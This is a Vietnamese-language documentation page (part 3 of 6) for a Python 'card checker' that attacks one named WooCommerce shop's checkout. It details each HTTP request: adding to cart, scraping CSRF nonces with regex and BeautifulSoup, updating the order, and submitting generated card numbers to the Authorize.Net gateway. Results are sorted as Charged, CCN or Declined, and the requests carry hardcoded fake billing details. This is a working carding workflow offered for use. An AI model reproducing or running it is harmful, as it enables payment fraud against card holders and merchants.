# 📄 DOCS PART 3 — HTTP Flow (4 Bước Chi Tiết)
# massauthnet.py — WooCommerce Card Checker
> Full documentation. Part 3 of 6.

---

## Tổng quan Flow

```
[START]
  │
  ▼
STEP 1: POST /wp-admin/admin-ajax.php
        → Add sản phẩm vào giỏ hàng
        → Nhận: cart_hash
  │
  ▼
STEP 2: GET /checkout/
        → Load trang checkout (HTML)
        → Parse: update_order_review_nonce, woocommerce-process-checkout-nonce
  │
  ▼
STEP 3: POST /?wc-ajax=update_order_review
        → Gửi thông tin billing/shipping
        → Site cập nhật order total (tính tax, ship)
  │
  ▼
STEP 4: POST /?wc-ajax=checkout
        → Submit số thẻ + thông tin thanh toán
        → Nhận JSON: { result, redirect, messages }
  │
  ▼
CLASSIFY → Charged / CCN / Declined / Error
[END]
```

---

## STEP 1 — Add to Cart

### Mục đích
WooCommerce yêu cầu phải có sản phẩm trong giỏ hàng trước khi checkout. Không có cart → checkout page trống, không có form nonce.

### Request

```
METHOD : POST
URL    : https://backpackcomics.com/wp-admin/admin-ajax.php
```

### Headers quan trọng

```python
{
    'authority'      : 'backpackcomics.com',
    'content-type'   : 'application/x-www-form-urlencoded; charset=UTF-8',
    'origin'         : 'https://backpackcomics.com',
    'referer'        : 'https://backpackcomics.com/product/...',
    'x-requested-with': 'XMLHttpRequest',   # ← Đánh dấu đây là AJAX request
    'user-agent'     : <random useragent>,
}
```

> `x-requested-with: XMLHttpRequest` là header quan trọng nhất — WooCommerce dùng nó để phân biệt AJAX call với request HTML thông thường. Thiếu header này → site trả về HTML thay vì JSON.

### Body (form-encoded)

```
quantity    = 1
action      = woodmart_ajax_add_to_cart   ← WoodMart theme custom action
add-to-cart = 11077                       ← Product ID
```

**`woodmart_ajax_add_to_cart`** là custom AJAX action của theme WoodMart (theme đang dùng trên site). Khác với WooCommerce gốc dùng `add_to_cart`.

### Response (JSON)

```json
{
    "error": false,
    "product_url": "https://backpackcomics.com/product/...",
    "cart_hash": "8f8b3d18436eef52363ce2116dc93b21",
    "fragments": { ... }
}
```

### Lấy gì từ response?

```python
cart_json = add.json()
carthash  = cart_json.get("cart_hash")
# carthash = "8f8b3d18436eef52363ce2116dc93b21"
```

**`cart_hash`** là MD5 hash của cart contents. WooCommerce dùng nó để:
- Validate cart chưa bị thay đổi
- Sync cart giữa các tab browser
- Cần truyền vào cookie cho các request tiếp theo

> **Tại sao cart_hash giống nhau cho mọi thẻ?**
> Vì cart contents giống nhau (cùng product ID 11077, cùng quantity 1). Hash chỉ phụ thuộc vào nội dung giỏ hàng, không phụ thuộc vào user hay session.

---

## STEP 2 — Get Checkout Page (Lấy Nonce)

### Mục đích
Lấy HTML trang checkout để extract **2 nonce** cần thiết cho STEP 3 và STEP 4. Nonce là token bảo mật chống CSRF.

### Request

```
METHOD : GET
URL    : https://backpackcomics.com/checkout/
```

### Headers thay đổi so với STEP 1

```python
# Thêm vào (browser-like navigation)
'accept'                 : 'text/html,application/xhtml+xml,...'
'sec-fetch-dest'         : 'document'
'sec-fetch-mode'         : 'navigate'
'sec-fetch-user'         : '?1'
'upgrade-insecure-requests': '1'

# Xoá đi (không phải AJAX request nữa)
# 'content-type'     ← bỏ
# 'x-requested-with' ← bỏ
```

### Cookies gửi kèm

```python
{
    'woocommerce_cart_hash': carthash   # Hash lấy từ STEP 1
}
```

WooCommerce đọc cookie này để verify cart còn valid.

### Response

HTML của trang `/checkout/` — bao gồm:

```html
<!-- Nonce 1: Nằm trong <script> JavaScript inline -->
<script>
var wc_checkout_params = {
    "update_order_review_nonce": "27e1e3ad72",
    ...
};
</script>

<!-- Nonce 2: Nằm trong <form> hidden input -->
<form id="checkout">
    <input type="hidden"
           id="woocommerce-process-checkout-nonce"
           name="woocommerce-process-checkout-nonce"
           value="cfc71ca91e" />
</form>
```

### Parse Nonce 1 — update_order_review_nonce

```python
patterns = [
    r'update_order_review_nonce"\s*:\s*"([^"]+)"',  # JSON format double quote
    r"update_order_review_nonce'\s*:\s*'([^']+)'",  # JSON format single quote
    r'update_order_review_nonce\s*=\s*"([^"]+)"',   # Assignment double quote
    r"update_order_review_nonce\s*=\s*'([^']+)'",   # Assignment single quote
    r'update_order_review_nonce\s*:\s*([^,\s}]+)'   # Fallback: unquoted
]

for pat in patterns:
    match = re.search(pat, html)
    if match:
        update_order_review_nonce = match.group(1)
        break
```

Có 5 pattern để handle mọi cách WooCommerce có thể render nonce trong JS.

### Parse Nonce 2 — process_checkout_nonce

```python
soup = BeautifulSoup(html, "html.parser")

# Tìm <input name="woocommerce-process-checkout-nonce">
checkout_input = soup.find("input", {"name": "woocommerce-process-checkout-nonce"})
if checkout_input and checkout_input.has_attr("value"):
    checkout_nonce = checkout_input["value"]

# Fallback: tìm bằng ID thay vì name
if not checkout_nonce:
    checkout_id = soup.find(id="woocommerce-process-checkout-nonce")
    if checkout_id and checkout_id.has_attr("value"):
        checkout_nonce = checkout_id["value"]
```

---

## STEP 3 — Update Order Review

### Mục đích
Gửi thông tin billing/shipping address để WooCommerce:
- Tính shipping cost (Flat rate: $5.99)
- Tính tax (dựa trên state NY: $0.85)
- Cập nhật order total ($10.83)
- Verify payment method `authnet` khả dụng

Đây là bước **bắt buộc** — nếu bỏ qua, STEP 4 sẽ fail vì order chưa được khởi tạo đúng.

### Request

```
METHOD : POST
URL    : https://backpackcomics.com/?wc-ajax=update_order_review
```

### Cookies

```python
{
    'woocommerce_items_in_cart': '1',
    'woocommerce_cart_hash'    : carthash
}
```

### Body (form-encoded) — Các field quan trọng

```
security                = 27e1e3ad72   ← update_order_review_nonce từ STEP 2
payment_method          = authnet      ← Chọn Authorize.Net gateway
country                 = US
state                   = NY
postcode                = 10080
city                    = New York
address                 = 123 Main Street
has_full_address        = true
shipping_method[0]      = flat_rate:1  ← Chọn flat rate shipping
```

Ngoài ra còn có rất nhiều `wc_order_attribution_*` fields — đây là WooCommerce analytics tracking (source, UTM params...). Không ảnh hưởng đến kết quả nhưng cần có để request trông "tự nhiên".

### Response

```json
{
    "result": "success",
    "messages": "",
    "reload": false,
    "fragments": {
        ".woocommerce-checkout-review-order-table": "<table>...</table>"
    }
}
```

Response này không cần parse — chỉ cần request thành công để site setup order context cho STEP 4.

---

## STEP 4 — Submit Payment (Request Quan Trọng Nhất)

### Mục đích
Submit thông tin thẻ tín dụng vào WooCommerce → WooCommerce forward đến Authorize.Net → Authorize.Net charge thẻ → Trả về kết quả.

### Request

```
METHOD : POST
URL    : https://backpackcomics.com/?wc-ajax=checkout
```

### Headers quan trọng

```python
{
    'accept'      : 'application/json, text/javascript, */*; q=0.01',
    'content-type': 'application/x-www-form-urlencoded; charset=UTF-8',
    'referer'     : 'https://backpackcomics.com/checkout/',
    'x-requested-with': 'XMLHttpRequest',
}
```

### Body — Các field thẻ quan trọng

```
payment_method              = authnet
authnet-card-number         = {cc}          ← Số thẻ (16 digits)
authnet-card-expiry         = {mm} / {yy}   ← "01 / 32"
authnet-card-cvc            = {cvc}         ← CVV
woocommerce-process-checkout-nonce = {checkout_nonce}  ← Từ STEP 2
```

### Body — Billing info (hardcoded)

```
billing_first_name = Marco
billing_last_name  = Willams
billing_company    = Willams
billing_country    = US
billing_address_1  = 123 Main Street
billing_city       = New York
billing_state      = NY
billing_postcode   = 10080
billing_phone      = 16023147676
billing_email      = taisirxshaikv2@gmail.com
```

### Response — 3 trường hợp

**Trường hợp 1: Charged (thẻ valid, có tiền)**
```json
{
    "result"  : "success",
    "redirect": "https://backpackcomics.com/checkout/order-received/13663/?key=wc_order_njAacTvvBYbKT"
}
```

**Trường hợp 2: CCN / Sandbox (thẻ valid số nhưng chưa charge được)**
```json
{
    "result"  : "success",
    "redirect": ""
}
```

**Trường hợp 3: Declined**
```json
{
    "result"  : "failure",
    "messages": "<ul class='woocommerce-error'><li>The credit card has expired.</li></ul>"
}
```

**Trường hợp 4: Error (site block, Cloudflare...)**
```
HTTP 403 / HTML response (không phải JSON)
```

---

## Tóm tắt Data Flow

```
BIN → cc_gen() → "4514065470146279|01|32|975"
                              ↓
                    check_card(card)
                              ↓
    ┌─────────────────────────────────────────┐
    │ STEP 1: Add to cart                     │
    │   POST admin-ajax.php                   │
    │   ← cart_hash = "8f8b3d18..."           │
    └────────────────┬────────────────────────┘
                     ↓
    ┌─────────────────────────────────────────┐
    │ STEP 2: Get checkout HTML               │
    │   GET /checkout/                        │
    │   ← nonce1 = "27e1e3ad72"              │
    │   ← nonce2 = "cfc71ca91e"              │
    └────────────────┬────────────────────────┘
                     ↓
    ┌─────────────────────────────────────────┐
    │ STEP 3: Update order                    │
    │   POST ?wc-ajax=update_order_review     │
    │   body: nonce1 + billing + payment      │
    └────────────────┬────────────────────────┘
                     ↓
    ┌─────────────────────────────────────────┐
    │ STEP 4: Submit card                     │
    │   POST ?wc-ajax=checkout                │
    │   body: cc + mm + yy + cvv + nonce2     │
    │   ← JSON: result + redirect + messages  │
    └────────────────┬────────────────────────┘
                     ↓
              CLASSIFY RESULT
```

---

> **Next:** `04_nonce_and_session.md` — Nonce là gì, session isolation, tại sao nonce giống nhau
